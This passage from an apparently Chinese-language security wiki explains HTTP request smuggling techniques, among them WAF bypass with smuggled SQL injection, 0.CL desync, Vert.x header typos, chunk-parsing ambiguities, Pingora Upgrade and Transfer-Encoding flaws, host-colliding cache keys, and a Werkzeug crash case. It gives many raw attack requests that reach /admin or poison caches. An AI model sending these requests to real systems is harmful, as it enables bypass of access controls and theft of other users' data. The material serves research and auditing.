className=com.xx.xx.xx.BaseBPO&x=x&methodName=GetOptions4Json&params={"entityClassName":"com.xx.baseinfo.model.xx","textField":"account","valueField":"account","filters":[],"searchMode":"static","searchText":null,"sql":"select * from ds_user/*
0


```

- 请求走私-2

```http
GET / HTTP/1.1
User-Agent: */where ID='202408281744'","values":null,"orderBys":[],"topCount":500,"distinct":false}&types=0
Host: xx.xx.cn
Cookie: JSESSIONID=5CE15C63A6ACC83C5CF5D9B7B89B1C91
Pragma: no-cache
Cache-Control: no-cache
Sec-Ch-Ua: "Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Windows"
Upgrade-Insecure-Requests: 1
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7,zh-HK;q=0.6,ja-JP;q=0.5,ja;q=0.4
Dnt: 1
Sec-Gpc: 1
Priority: u=0, i
Connection: keep-alive


```

由于存在 **请求走私（TE.0）**，**请求走私-1** 在后端会被视为两个请求，但在 WAF 眼中这只是一个没有触发规则的奇怪请求包，所以通过了 WAF 检测。随后被走私请求的 `CL` 被设置为 `500`，该设置会迫使后端吞并 **请求走私-2** 数据，直至长度满足 `500`；此时只要精心构造 **请求走私-2**，就可绕过 WAF 进行漏洞利用。正如上面的请求示例，实际上后端接收到的被走私请求的完整请求为：

```http
POST /signup/request/component HTTP/1.1
Host: xx.xx.cn
Accept: */*
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded
XContent-Type: multipart/form-data
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive
Content-Length: 500

className=com.xx.framework.xx.xx&x=x&methodName=GetOptions4Json&params={"entityClassName":"com.xx.baseinfo.model.xx","textField":"account","valueField":"account","filters":[],"searchMode":"static","searchText":null,"sql":"select * from ds_user/*
0

GET / HTTP/1.1
User-Agent: */where ID='202408281744'","values":null,"orderBys":[],"topCount":500,"distinct":false}&types=0
```

执行的 SQL 语句为：

```sql
select * from ds_user/*
0

GET / HTTP/1.1
User-Agent: */where ID='202408281744'
```

## 4.5 `0.CL` 场景

在 `0.CL` 情形中，请求的 `Content-Length` 值被拆到下一行（冒号后换行）：

```http
GET /Logon HTTP/1.1
Host: <redacted>
Content-Length:
 7

GET /404 HTTP/1.1
X: Y
```

前端不把 `Content-Length` 计入，因此只把第一个请求（示例中直到 `7`）发给后端。然而后端看到了 `Content-Length`，会等待一个永远不会到来的 body——因为前端已经在等待响应，形成死锁。

不过，如果能向后端发送一个「在接收请求体之前就会先响应」的请求，这个死锁就不会出现。例如在 IIS 中，向 `/con` 这类保留设备名发送请求就会发生这种情况（依据见 Microsoft 命名文档 [链-07](https://learn.microsoft.com/en-us/windows/win32/fileio/naming-a-file)）；这样初始请求会立即得到响应，第二个请求就会包含受害者的请求：

```http
GET / HTTP/1.1
X: yGET /victim HTTP/1.1
Host: <redacted>
```

这足以制造 desync，但到此为止尚无直接危害。

进一步地，可通过 **double desync 把 0.CL 转为 CL.0** [链-02](https://portswigger.net/research/http1-must-die)。

## 4.6 Vert.x 部分头名比较（`Content-Xength`）

在受影响的 Vert.x HTTP/1.x 版本（5.0.0–5.0.12、5.1.0–5.1.9 与 5.2.0）中，`VertxHttpRequestDecoder` 比较 14 字节的 header 名时没有检查第 8 个字节偏移，因此把 `Content-Xength` 解释成 `Content-Length`，而反向代理把该拼写错误当作普通头。这就在不需要畸形 `Content-Length` 头的情况下产生了 `0.CL` framing 分裂 [链-40](https://github.com/eclipse-vertx/vert.x/commit/317c778d7fdd92a2fb0757dabc68a31f8c98edb0)[链-42](https://research.jfrog.com/post/byte-debt-vertx-header-typo-session-fixation/)。

**单独使用**这个拼写错误：如果再带一个真正的 `Content-Length`，Netty 会因重复长度值返回 `400` [链-42](https://research.jfrog.com/post/byte-debt-vertx-header-typo-session-fixation/)。

```http
Content-Xength: 50
```

没有 body 时，代理完成了请求转发，但后端仍期待 50 字节。等待 body 的端点会导致超时；会提前响应的端点则可能把这笔「字节债（byte debt）」留在池化的后端连接上，下一个请求的字节就被当作缺失的 body 消费掉。仅凭超时不能证明跨用户 desync；必须有共享的持久后端连接 [链-42](https://research.jfrog.com/post/byte-debt-vertx-header-typo-session-fixation/)。

对于前面的 double desync，字节债必须计入下一个请求的 header 块**按代理转发后**的字节数，包括代理插入或重写的头 [链-02](https://portswigger.net/research/http1-must-die)[链-42](https://research.jfrog.com/post/byte-debt-vertx-header-typo-session-fixation/)。改变字节债长度，并把干净响应与一个带解析错误的丢弃请求作对比，有助于找出正确对齐 [链-41](https://portswigger.net/blog/http-1-1-must-die-conquering-the-0-cl-challenge#solution-b-calculating-the-offset-of-the-injected-headers)[链-42](https://research.jfrog.com/post/byte-debt-vertx-header-typo-session-fixation/)。如果排队完成的请求留下了未读响应，代理可能丢弃连接；[dangling-byte 变体](#94-dangling-byte-响应队列投毒)用于解决这种响应队列障碍 [链-42](https://research.jfrog.com/post/byte-debt-vertx-header-typo-session-fixation/)。

## 4.7 分块扩展与块行终止符歧义（funky chunks）

在 chunked body 中，每个 chunk 以 size 行开始：十六进制长度、`;` 之后可选的 **chunk extensions**（例如 `e;foo=bar`），以及 CRLF。chunk 行只有 `\r\n` 才是合法终止符：RFC 对请求行和头部允许的「单独 `\n`」例外不适用于 chunked body。实践中很多解析器很宽松：有的接受裸 `\n`（或 `\r`、`\rX`）作为行尾，有的在 chunk data 后跳过任意两个字节当作 `\r\n`，还有的接受超长 chunk 并忽略声明长度之后的多余字节（「spill」）[链-38](https://w4ke.info/2025/06/18/funky-chunks.html)。

**记号与术语**

- `A.B`＝前端代理按 A 解析、后端服务器按 B 解析（顺序为 proxy . server）。
- `TERM`＝terminator（行终止符），合法值是 `\r\n`；宽松解析器接受 `\n`、`\r`、`\rX` 或任意两字节。
- `EXT`＝chunk extension（chunk size 之后以 `;` 开头的扩展段）。
- `SPILL`＝超出 chunk 声明长度的溢出字节。
- `TRAIL`＝chunked trailer 段（`0\r\n` 之后）。
- `overread`＝固定跳过两个字节当 CRLF，吃掉下一个 size 行 1 字节的变体。

当前端与后端以不同方式宽松时，它们会对 chunk 的起止位置产生分歧。这种分歧不依赖 `Content-Length` 与 `Transfer-Encoding` 的混淆，而且 chunk extensions 可以合法转发（许多中间层会剥离或规范化它们）。该研究给出的变体命名如下 [链-38](https://w4ke.info/2025/06/18/funky-chunks.html)：

- **TERM.EXT（terminator.extension）**：代理把 chunk extension 中的某个序列（例如裸 `\n`）读作行尾，而服务器把它读作扩展的一部分。
- **EXT.TERM（extension.terminator）**：代理把该序列读作扩展的一部分，而服务器把它读作行尾。
- **TERM.SPILL / SPILL.TERM（terminator.spill / spill.terminator）**：一端接受超长 chunk 并忽略 spill，另一端在这些额外字节中找到了行终止符（例如把 `XX` 当作 CRLF，或 `\rX`）。

补充篇还加入了 **overreads**（一端总是固定消费两个字节作为 CRLF，而另一端接受一字节或空终止符，于是吃掉下一个 size 行的一个字节，导致 chunk 大小不同）以及 **TRAIL.TERM / TERM.TRAIL**（chunked trailer 段中的裸 `\n`）。TERM.TRAIL 还需要后端存在提前响应的 gadget [链-39](https://w4ke.info/2025/10/29/funky-chunks-2.html)。

TERM.EXT 示例：代理在 `2;\n` 处结束 size 行，把 `xx` 当作 2 字节 chunk 读取，然后把 `45` 当作第二个 chunk 的大小，其中隐藏着 `GET /two`。服务器把 `\nxx` 当作扩展的一部分，于是 `45` 成为第一个 chunk 的 2 字节数据，`0` 结束 body，`GET /two` 成为新请求 [链-38](https://w4ke.info/2025/06/18/funky-chunks.html)：

```http
GET /one HTTP/1.1\r\n
Host: localhost\r\n
Transfer-Encoding: chunked\r\n
\r\n
2;\n
xx\r\n
45\r\n
0\r\n
\r\n
GET /two HTTP/1.1\r\n
Host: localhost\r\n
Transfer-Encoding: chunked\r\n
\r\n
0\r\n
\r\n
```

![TERM.EXT 双视角对照：代理按 TERM、后端按 EXT 切分](./assets/funky-chunks-term-ext.svg)

<table border="1" cellspacing="0" cellpadding="6">
<tr>
<th align="left">前端代理视角（TERM）</th>
<th align="left">后端服务器视角（EXT）</th>
</tr>
<tr>
<td valign="top"><pre><code>GET /one HTTP/1.1\r\n
Host: localhost\r\n
Transfer-Encoding: chunked\r\n
\r\n
<span style="background-color:#ffc6bf">2;\n</span> <small style="color:#777">chunk header</small>
<span style="background-color:#ffc6bf">xx\r\n</span> <small style="color:#777">chunk body</small>
<span style="background-color:#bfd3ff">45\r\n</span> <small style="color:#777">chunk header</small>
<span style="background-color:#bfd3ff">0\r\n</span> <small style="color:#777">chunk body</small>
<span style="background-color:#bfd3ff">\r\n</span>
<span style="background-color:#bfd3ff">GET /two HTTP/1.1\r\n</span>
<span style="background-color:#bfd3ff">Host: localhost\r\n</span>
<span style="background-color:#bfd3ff">Transfer-Encoding: chunked\r\n</span>
<span style="background-color:#bfd3ff">\r\n</span>
<span style="background-color:#ffeabf">0\r\n</span> <small style="color:#777">last chunk</small>
<span style="background-color:#ffeabf">\r\n</span></code></pre></td>
<td valign="top"><pre><code>GET /one HTTP/1.1\r\n
Host: localhost\r\n
Transfer-Encoding: chunked\r\n
\r\n
<span style="background-color:#ffc6bf">2;\nxx\r\n</span> <small style="color:#777">chunk header</small>
<span style="background-color:#ffc6bf">45\r\n</span> <small style="color:#777">chunk body</small>
<span style="background-color:#ffeabf">0\r\n</span> <small style="color:#777">last chunk</small>
<span style="background-color:#ffeabf">\r\n</span>
<span style="background-color:#bfd3ff">GET /two HTTP/1.1\r\n</span> <small style="color:#777">请求 #2</small>
<span style="background-color:#bfd3ff">Host: localhost\r\n</span>
<span style="background-color:#bfd3ff">Transfer-Encoding: chunked\r\n</span>
<span style="background-color:#bfd3ff">\r\n</span>
<span style="background-color:#bfd3ff">0\r\n</span>
<span style="background-color:#bfd3ff">\r\n</span></code></pre></td>
</tr>
</table>

图例：<span style="background-color:#ffc6bf">红</span> = chunk 1；<span style="background-color:#bfd3ff">蓝</span> = chunk 2 / 被隐藏的 `GET /two`；<span style="background-color:#ffeabf">橙</span> = last chunk。

SPILL.TERM 示例：代理忽略 `AAAAA` 之后的 spill `\rX2`，把 `45` 当作下一个 chunk 大小。服务器把 `\rX` 当作行终止符，把 `2` 读作下一个 chunk 大小，并把 `45` 当作其数据 [链-38](https://w4ke.info/2025/06/18/funky-chunks.html)：

```http
5\r\n
AAAAA\rX2\r\n
45\r\n
0\r\n
\r\n
GET /two HTTP/1.1\r\n
...
```

![SPILL.TERM 双视角对照：代理按 SPILL、后端按 TERM 切分](./assets/funky-chunks-spill-term.svg)

<table border="1" cellspacing="0" cellpadding="6">
<tr>
<th align="left">前端代理视角（SPILL）</th>
<th align="left">后端服务器视角（TERM）</th>
</tr>
<tr>
<td valign="top"><pre><code>GET /one HTTP/1.1\r\n
Host: localhost\r\n
Transfer-Encoding: chunked\r\n
\r\n
<span style="background-color:#ffc6bf">5\r\n</span> <small style="color:#777">chunk header</small>
<span style="background-color:#ffc6bf">AAAAA\rX2\r\n</span> <small style="color:#777">chunk body</small>
<span style="background-color:#bfd3ff">45\r\n</span> <small style="color:#777">chunk header</small>
<span style="background-color:#bfd3ff">0\r\n</span> <small style="color:#777">chunk body</small>
<span style="background-color:#bfd3ff">\r\n</span>
<span style="background-color:#bfd3ff">GET /two HTTP/1.1\r\n</span>
<span style="background-color:#bfd3ff">Host: localhost\r\n</span>
<span style="background-color:#bfd3ff">Transfer-Encoding: chunked\r\n</span>
<span style="background-color:#bfd3ff">\r\n</span>
<span style="background-color:#ffeabf">0\r\n</span> <small style="color:#777">last chunk</small>
<span style="background-color:#ffeabf">\r\n</span></code></pre></td>
<td valign="top"><pre><code>GET /one HTTP/1.1\r\n
Host: localhost\r\n
Transfer-Encoding: chunked\r\n
\r\n
<span style="background-color:#ffc6bf">5\r\n</span> <small style="color:#777">chunk header</small>
<span style="background-color:#ffc6bf">AAAAA\rX</span> <small style="color:#777">chunk body</small>
<span style="background-color:#bfd3ff">2\r\n</span> <small style="color:#777">chunk header</small>
<span style="background-color:#bfd3ff">45\r\n</span> <small style="color:#777">chunk body</small>
<span style="background-color:#ffeabf">0\r\n</span> <small style="color:#777">last chunk</small>
<span style="background-color:#ffeabf">\r\n</span>
<span style="background-color:#bfd3ff">GET /two HTTP/1.1\r\n</span> <small style="color:#777">请求 #2</small>
<span style="background-color:#bfd3ff">Host: localhost\r\n</span>
<span style="background-color:#bfd3ff">Transfer-Encoding: chunked\r\n</span>
<span style="background-color:#bfd3ff">\r\n</span>
<span style="background-color:#bfd3ff">0\r\n</span>
<span style="background-color:#bfd3ff">\r\n</span></code></pre></td>
</tr>
</table>

图例：<span style="background-color:#ffc6bf">红</span> = chunk 1；<span style="background-color:#bfd3ff">蓝</span> = chunk 2 / 被隐藏的 `GET /two`；<span style="background-color:#ffeabf">橙</span> = last chunk。

黑盒检测使用超时探针，思路类似经典 CL.TE / TE.CL 时间技术。有漏洞的前端会在第一个 `0\r\n\r\n` 处停止并丢弃 body 的最后部分，后端则在等待缺失的数据，于是响应延迟。下面是 TERM.EXT 探针（EXT.TERM 则把 `10` / `1f` 改成 `22` / `c`）[链-38](https://w4ke.info/2025/06/18/funky-chunks.html)：

```http
POST / HTTP/1.1\r\n
Host: localhost\r\n
Transfer-Encoding: chunked\r\n
\r\n
2;\n
xx\r\n
10\r\n
1f\r\n
AAAABBBBCCCC\r\n
0\r\n
\r\n
DDDDEEEEFFFF\r\n
0\r\n
\r\n
```

延迟出现后，用一个被走私的请求确认，例如被前端拦截的 `GET /admin`。要给走私请求一个超大的 `Content-Length` 并流水线发第二个请求，或同一连接上继续发后续请求，才能看到它的响应 [链-38](https://w4ke.info/2025/06/18/funky-chunks.html)。smugchunks [链-03](https://github.com/JeppW/smugchunks) 扫描器自动化这些探针（包括 TERM.SPILL / SPILL.TERM 载荷以及补充篇的额外盲探针）；HTTP Garden [链-04](https://github.com/narfindustries/http-garden) 可对比不同实现之间的 chunk 解析 [链-38](https://w4ke.info/2025/06/18/funky-chunks.html)[链-39](https://w4ke.info/2025/10/29/funky-chunks-2.html)。例如，Google Cloud Classic Application Load Balancer（把扩展中的 `\n` 当作终止符）位于 AIOHTTP（不这么认为）之前时，可被 TERM.EXT 利用 [链-38](https://w4ke.info/2025/06/18/funky-chunks.html)。修复方法是让前端规范化 chunked body：剥离 extensions 与 spill、把终止符改写为 `\r\n`，或改用 `Content-Length` 重新封装 body [链-38](https://w4ke.info/2025/06/18/funky-chunks.html)。

## 4.8 2026 新兴触发族

近期的大规模 desync 研究提出了几个可复用的**非经典触发**，值得在 CL.TE / TE.CL / TE.0 之外测试 [链-36](https://portswigger.net/research/can-ai-do-novel-security-research)：

- **HTTP/1.0 + `Transfer-Encoding`**：有些链路一旦存在 `Transfer-Encoding` 就改变 framing，即使其值不是 `chunked`。`Transfer-Encoding: gzip` 足以触发 CL.0 风格 desync，因为一端仍采信 `Content-Length`，另一端把该 HTTP/1.0 消息当作错误 framing [链-36](https://portswigger.net/research/can-ai-do-novel-security-research)。
- **请求内的响应语义**：当某个组件复用了响应侧 multipart 逻辑并把请求当作无 body，而另一端仍采信 `Content-Length` 时，`Content-Type: multipart/byteranges` 可以像 CL.0 触发器一样工作。这泛化为 **Shared-Parser Confusion**：还应在请求内测试 `Location`、`Set-Cookie`、`Range`、缓存失效以及 CONNECT 隧道状态变化等面向响应的特性 [链-36](https://portswigger.net/research/can-ai-do-novel-security-research)。
- **Dual-matching `Content-Length`**：有些服务器把**任意重复 `Content-Length`** 当作「无 body」，即使两个值完全相同、合法且正好等于 body 大小。另一跳可能接受共同的 length，从而在其余 framing 都很干净的情况下造成 CL.0 风格 desync。第二个头加前导空格或类 obs-fold 的摆放方式也值得测试 [链-36](https://portswigger.net/research/can-ai-do-novel-security-research)。
- **CONNECT 隧道混淆**：成功 `CONNECT` 之后，CONNECT 请求的尾部字节可以给下一个请求加上前缀（例如 `XGET ...`）。这主要在前端会把 CONNECT 转发给上游时有意义 [链-36](https://portswigger.net/research/can-ai-do-novel-security-research)。

最小 dual-matching 探针：

```http
GET / HTTP/1.1
Host: target
Content-Length: 28
Content-Length: 28

GET /x HTTP/5.1
X: X
```

后续 victim 请求收到 `505 HTTP Version Not Supported`，是内嵌请求越过边界的强信号 [链-36](https://portswigger.net/research/can-ai-do-novel-security-research)。

## 4.9 反向代理解析隐患：过早 `Upgrade` 透传（Pingora 2026）

一批 2026 年的 Pingora 缺陷值得关注，因为它们展示了**超出经典 CL.TE / TE.CL 的 desync 原语**。可复用的经验是：只要代理**过早停止解析**、**以不同于后端的方式规范化 `Transfer-Encoding`**，或**对请求体回退到读到连接关闭**，即使没有传统的 CL/TE 歧义也可能产生前后端 desync [链-32](https://xclow3n.com/post/breaking-pingora/)[链-33](https://github.com/cloudflare/pingora/security/advisories/GHSA-xq2h-p299-vjwv)[链-34](https://github.com/cloudflare/pingora/security/advisories/GHSA-hj7x-879w-vrp7)[链-35](https://github.com/cloudflare/pingora/security/advisories/GHSA-f93w-pcj3-rggc)。

如果反向代理一看到 `Upgrade` 头就**切换到原始隧道 / 透传模式**，而不等后端用 `101 Switching Protocols` 确认切换，就可以在同一 TCP 流里走私第二个请求：

```http
GET / HTTP/1.1
Host: target.com
Upgrade: anything
Content-Length: 0

GET /admin HTTP/1.1
Host: target.com
```

前端只解析第一个请求，然后把剩余部分当作原始字节转发。后端把追加的字节解析为来自代理受信任 IP 的新请求。这尤其适合：

- 绕过代理 ACL、WAF 规则、认证检查与速率限制。
- 触达只信任反向代理 IP 的内部端点。
- 在复用的后端连接上触发跨用户响应队列投毒。

审计代理时，始终测试**任意** `Upgrade` 值是否会触发透传，并确认切换发生在前端收到后端 `101` **之前**还是**之后**。

## 4.10 反向代理解析隐患：`Transfer-Encoding` 规范化与 HTTP/1.0 close-delimited 回退

另一种有用的模式是：

1. 代理看到存在 `Transfer-Encoding`，于是剥离 `Content-Length`。
2. 代理**未能正确规范化 TE**。
3. 代理此时**没有可识别的 framing**，于是对 HTTP/1.0 回退到 **close-delimited 请求体**。
4. 后端正确理解 TE，并把 `0\r\n\r\n` 之后的字节当作新请求。

常见触发方式：

- **逗号分隔的 TE 列表未被解析**：

```http
GET / HTTP/1.0
Host: target.com
Connection: keep-alive
Transfer-Encoding: identity, chunked
Content-Length: 29

0

GET /admin HTTP/1.1
X:
```

- **重复 TE 头未被合并**：

```http
POST /legit HTTP/1.0
Host: target.com
Connection: keep-alive
Transfer-Encoding: identity
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: target.com
X:
```

重要的审计检查点：

- 前端是否解析**最后一个** TE token（`chunked` 在最后时的规范要求）？
- 前端是否使用**全部** `Transfer-Encoding` 头，而不只是第一个？
- 能否用 **HTTP/1.0** 强制触发 read-until-close 请求体模式？
- 代理是否曾经允许 **close-delimited 请求体**？这本身就是高价值的 desync 气味。

这一类从外部看很像 CL.TE，但真正的原语是：**TE 存在 → CL 被剥离 → 未识别出合法 framing → 请求体被转发到连接关闭**。

## 4.11 反向代理解析隐患：仅按路径的缓存键

同一轮 Pingora 审计还暴露了一种危险的缓存反模式：缓存键**只根据 URI 路径**生成，忽略 `Host`、scheme 或 port。在多租户或多虚拟主机部署中，不同主机就会碰撞到同一个缓存条目：

```http
GET /api/data HTTP/1.1
Host: evil.com
```

```http
GET /api/data HTTP/1.1
Host: victim.com
```

如果两个请求映射到同一个缓存键（`/api/data`），一个租户就能投毒另一个租户的内容。如果源站把 `Host` 头反射到重定向、CORS、HTML 或脚本 URL 中，低价值的 Host 反射就可能变成**跨用户存储型缓存投毒**。

审查缓存时，确认键至少包含：

- `Host` / 虚拟主机身份
- 行为不同时的 scheme（`http` vs `https`）
- 多个应用共享同一缓存命名空间时的 port

---

# 0x05 非标准触发：破坏服务器与 hop-by-hop

## 5.1 通过破坏网络服务器触发请求走私（Werkzeug / twisty-python）

此技术在某些场景中也很有用：可以在**读取初始 HTTP 数据时破坏网络服务器**，但**不关闭连接**。这样，HTTP 请求的**主体**将被视为**下一个 HTTP 请求**。

例如，如[这篇文章](https://mizu.re/post/twisty-python)所述，在 Werkzeug 中，可以发送一些 **Unicode** 字符导致服务器**崩溃**。然而，如果 HTTP 连接使用 `Connection: keep-alive` 头创建，请求的主体将不会被读取，连接仍将保持打开状态，因此请求的**主体**将被视为**下一个 HTTP 请求**。相关服务器实现参见 [Werkzeug Debug Exposure](../../Web%20Servers%20%26%20Middleware/Werkzeug%20Debug%20Exposure/README.md)。

### 5.1.1 机制：WSGI 懒读取

**twisty-python**（[mizu.re](https://mizu.re/post/twisty-python)）文章中请求走私的原理，在于 WSGI 对「请求头」和「请求体」的处理机制：

- **请求头**：服务器启动后，当一个新的 HTTP 连接到来时，WSGI 服务器会先同步地读取并解析请求头，获取方法（`GET`、`POST` 等）、路径、查询参数、`Content-Length`/`Transfer-Encoding` 等。解析完成后，服务器将这些信息存储进 `environ`（WSGI 规范下的环境变量字典），然后再将控制权交给你的 WSGI 应用（例如 Flask 应用）。
- **请求体（Body）**：WSGI 规范约定，服务器会在 `environ` 中提供一个可读的文件流对象（即 `wsgi.input`），应用需要时才去从里面读取数据。换言之，如果你的 Flask 视图函数根本没有访问诸如 `request.data`、`request.form`、`request.files` 等，底层服务器就不会把请求体的全部数据一次性读到内存里，而是留在 TCP 或其他底层缓存中，只有当你调用这些方法才会触发对 `wsgi.input` 的实际读取。这个行为可理解为 **「懒读取」（lazy loading）** 或「按需读取」。

走私成立的三个条件：

1. 应用程序没有主动读取请求体。
2. `Connection: keep-alive` + 编码错误导致应用程序无法执行 `self.end_headers()`，TCP 连接处于一直被打开状态。
3. `WSGIRequestHandler.run_wsgi().execute()` 数据清理机制存在问题，`while selector.select(timeout=0.01)` 条件中 `timeout` 设置不合理。调试过程中发现只要不主动读取请求体，`while selector.select(timeout=0.01)` 条件就一定被跳过，导致请求体并没有被成功清除，残留在缓存中。所以，一旦应用程序没有执行 `self.end_headers()`，必触发请求走私漏洞。

```python
def execute(app: WSGIApplication) -> None:
        application_iter = app(environ, start_response)
        try:
            for data in application_iter:
                write(data)
            if not headers_sent:
                write(b"")
            if chunk_response:
                self.wfile.write(b"0\r\n\r\n")
        finally:
            # Check for any remaining data in the read socket, and discard it. This
            # will read past request.max_content_length, but lets the client see a
            # 413 response instead of a connection reset failure. If we supported
            # keep-alive connections, this naive approach would break by reading the
            # next request line. Since we know that write (above) closes every
            # connection we can read everything.
            selector = selectors.DefaultSelector()
            selector.register(self.connection, selectors.EVENT_READ)
            total_size = 0
            total_reads = 0

            # A timeout of 0 tends to fail because a client needs a small amount of
            # time to continue sending its data.
            while selector.select(timeout=0.01):
                # Only read 10MB into memory at a time.
                # data = self.rfile.read(10_000_000)
                print("[DEBUG] Enter finally block")
                data = self.rfile.read(10_000_000)
                print(f"[DEBUG] Read from rfile: {data}")
                total_size += len(data)
                total_reads += 1

                # Stop reading on no data, >=10GB, or 1000 reads. If a client sends
                # more than that, they'll get a connection reset failure.
                if not data or total_size >= 10_000_000_000 or total_reads > 1000:
                    break

            selector.close()

            if hasattr(application_iter, "close"):
                application_iter.close()
```

4. 响应头缓冲（`_headers_buffer`）**残留**：崩溃发生在响应头构建阶段——`send_response()`（状态行 + Server + Date）与 `send_header('Content-Type')` 已成功 append 进缓冲，崩在下一个头 `Set-Cookie` 的 latin-1 编码。`end_headers()` 未执行 → 缓冲**未 flush**。该缓冲是**连接级 handler 实例的持久属性**，跨请求存活；走私的第二个请求（HTTP/1.1）正常响应时把自己的响应头 append 进同一缓冲，其 `end_headers()` **一次性 flush 全部** → 客户端看到「200 OK 残头 + 404 头」粘合体（下方响应）——注意 200 OK 残头**没有** Set-Cookie、Content-Length 与结尾空行，直接拼接 404 状态行。

```http
POST /api?action=color&color=x%ef%bf%bex&callback=xxxxxxxxxxxxxxxxx HTTP/1.1
accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
accept-encoding: gzip, deflate, br, zstd
accept-language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7,zh-HK;q=0.6,ja-JP;q=0.5,ja;q=0.4
cache-control: no-cache
connection: keep-alive
cookie: session=eyJzY29yZXMiOltdfQ.Z9z_Og.sa4-tWpoqeqCI5ZrX0IK6JjTKTw
dnt: 1
host: 127.0.0.1:8000
pragma: no-cache
sec-ch-ua: "Not A(Brand";v="8", "Chromium";v="132", "Google Chrome";v="132"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Linux"
sec-fetch-dest: document
sec-fetch-mode: navigate
sec-fetch-site: none
sec-fetch-user: ?1
sec-gpc: 1
upgrade-insecure-requests: 1
user-agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 44

GET /sing3r HTTP/1.1
host: 127.0.0.1:8000

############### 请求响应分割 ###############

HTTP/1.1 200 OK
Server: Werkzeug/3.0.1 Python/3.11.9
Date: Sun, 23 Mar 2025 11:41:34 GMT
Content-Type: text/plain
Content-Length: 17
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.1 Python/3.11.9
Date: Sun, 23 Mar 2025 11:43:34 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 207
Connection: close

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>
```

至于为什么程序没有在时间窗口内读取到残留的请求数据？以下是来自 AI 的解释：

> 在标准的 WSGI 规范里，environ 中会包含一个名为 wsgi.input 的键，对应一个可读的类文件（file-like object）。**但这并不意味着「请求体的全部内容已经在 environ 里」**。更准确的说法是：
>
> 1. **wsgi.input 是一个「输入流」**
>    - 它是一个可以被应用读取的「接口」，并不保证所有请求体数据都已完整存储在内存里。
>    - 具体实现取决于服务器：有的服务器会在读取并解析完 HTTP 头后，把请求体缓存在内存或临时文件里，再通过 wsgi.input 提供给应用；也有的服务器会在应用第一次调用 wsgi.input.read() 时，再从 TCP 套接字「按需」读取数据。
> 2. **「存在于 environ」并不代表「完整缓存」**
>    - 当 WSGI 服务器初始化请求环境（environ）时，它就把 wsgi.input 这个键放进去——这是 WSGI 规范要求的，方便应用后续读取数据。
>    - 但这仅意味着「有一个可读的流可供应用使用」，并不等于「请求体数据已经全部读完并放在 environ 之中」。
>    - 换言之，environ["wsgi.input"] 通常只是一个指向底层流或缓冲区的「包装」对象，何时将数据真正取出、取多少，都要看服务器及应用的交互过程。
> 3. **不同服务器的行为各异**
>    - 一些服务器（如 Gunicorn 等）可能在一定大小阈值内把请求体全部读到内存或临时文件，然后应用再通过 wsgi.input 读取实际上已缓存的数据。
>    - 另一些（或同一服务器的不同配置）可能按需从 TCP socket 里边读边交给 wsgi.input。
>    - 开发服务器（例如 Werkzeug 内置的 run_simple）通常会简化某些流程，但在任何情况下，wsgi.input 依然只是一个符合「文件-like」接口的对象，保证应用可以 .read() 等方法来获取请求体。
>
> **小结**
>
> - 「environ 中提供一个可读的文件流对象，即 wsgi.input」：这句话是正确的，符合 WSGI 规范。
> - 「也就是说请求体已经在初始化 environ 之后就存储在 environ 中」：这句话需要更精准——WSGI 规范只要求 `environ["wsgi.input"]` 是可以读取请求体的对象，但不保证「所有数据都已完整放在内存或 environ 本身」。实际上，只是在 environ 创建时就把读取请求体的方法（流）放进去了，请求体数据可能在后续（第一次或多次 .read() 时）才真正从底层 socket 或缓存中被取到应用里。
> - 更贴切的描述是：WSGI 服务器在解析完请求头后，会在 environ 里放置 wsgi.input 这个文件流对象。应用若需要请求体，就会调用该流的 read() 方法来获取，数据可能在服务器端做过部分或全部缓存，也可能是实时从网络读取，并不一定在创建 environ 的那一刻就已经完整「存储」到内存中。

### 5.1.2 源码验证：崩溃点与残留缓冲（Flask 3.0.1 + Werkzeug 3.0.1 本地复现）

> 注：本节与 6.4.1 的版本限定不一致——本节为 Flask 3.0.1 + Werkzeug 3.0.1（响应头显示 Python 3.11.9），6.4.1 标 Python 3.13；照录原文，版本存疑。

**崩溃点**（Werkzeug `write()` 发送响应头时，`http.server` 的 latin-1 严格编码）：

```python
# werkzeug/serving.py write() —— 首次 write 时发送响应头
self.send_response(code, msg)          # http.server L362-365：
#   send_response_only(200)  → buffer += "HTTP/1.1 200 OK\r\n"
#   send_header('Server')    → buffer += Server 行
#   send_header('Date')      → buffer += Date 行
for key, value in headers_sent:        # L265
    self.send_header(key, value)       # L266

# http.server send_header L386-387：
self._headers_buffer.append(
    ("%s: %s\r\n" % (keyword, value)).encode('latin-1', 'strict'))
#   ↑ Set-Cookie: color=...￿ → UnicodeEncodeError ← 崩溃
#   （U+FFFF > 255，latin-1 无法编码；Content-Type 等前面的头已成功入缓冲）
```

**崩溃后 Werkzeug 做了什么**（并非「发送 200 OK 伪响应」）：

```python
# run_wsgi 的 except Exception（L365-385）
if status_sent is not None and chunk_response:
    self.close_connection = True       # chunk_response 崩溃时为 False，跳过
try:
    if status_sent is None:            # status_sent 崩溃时已被置位 → 不回滚
        status_set = None
        headers_set = None
    execute(InternalServerError())     # 尝试发 500
    # → InternalServerError 走 start_response → headers_set 非 None
    #   → AssertionError("Headers already set") → 被 except Exception: pass 吞掉
    # → 没有任何错误响应发出，_headers_buffer 原样残留
```

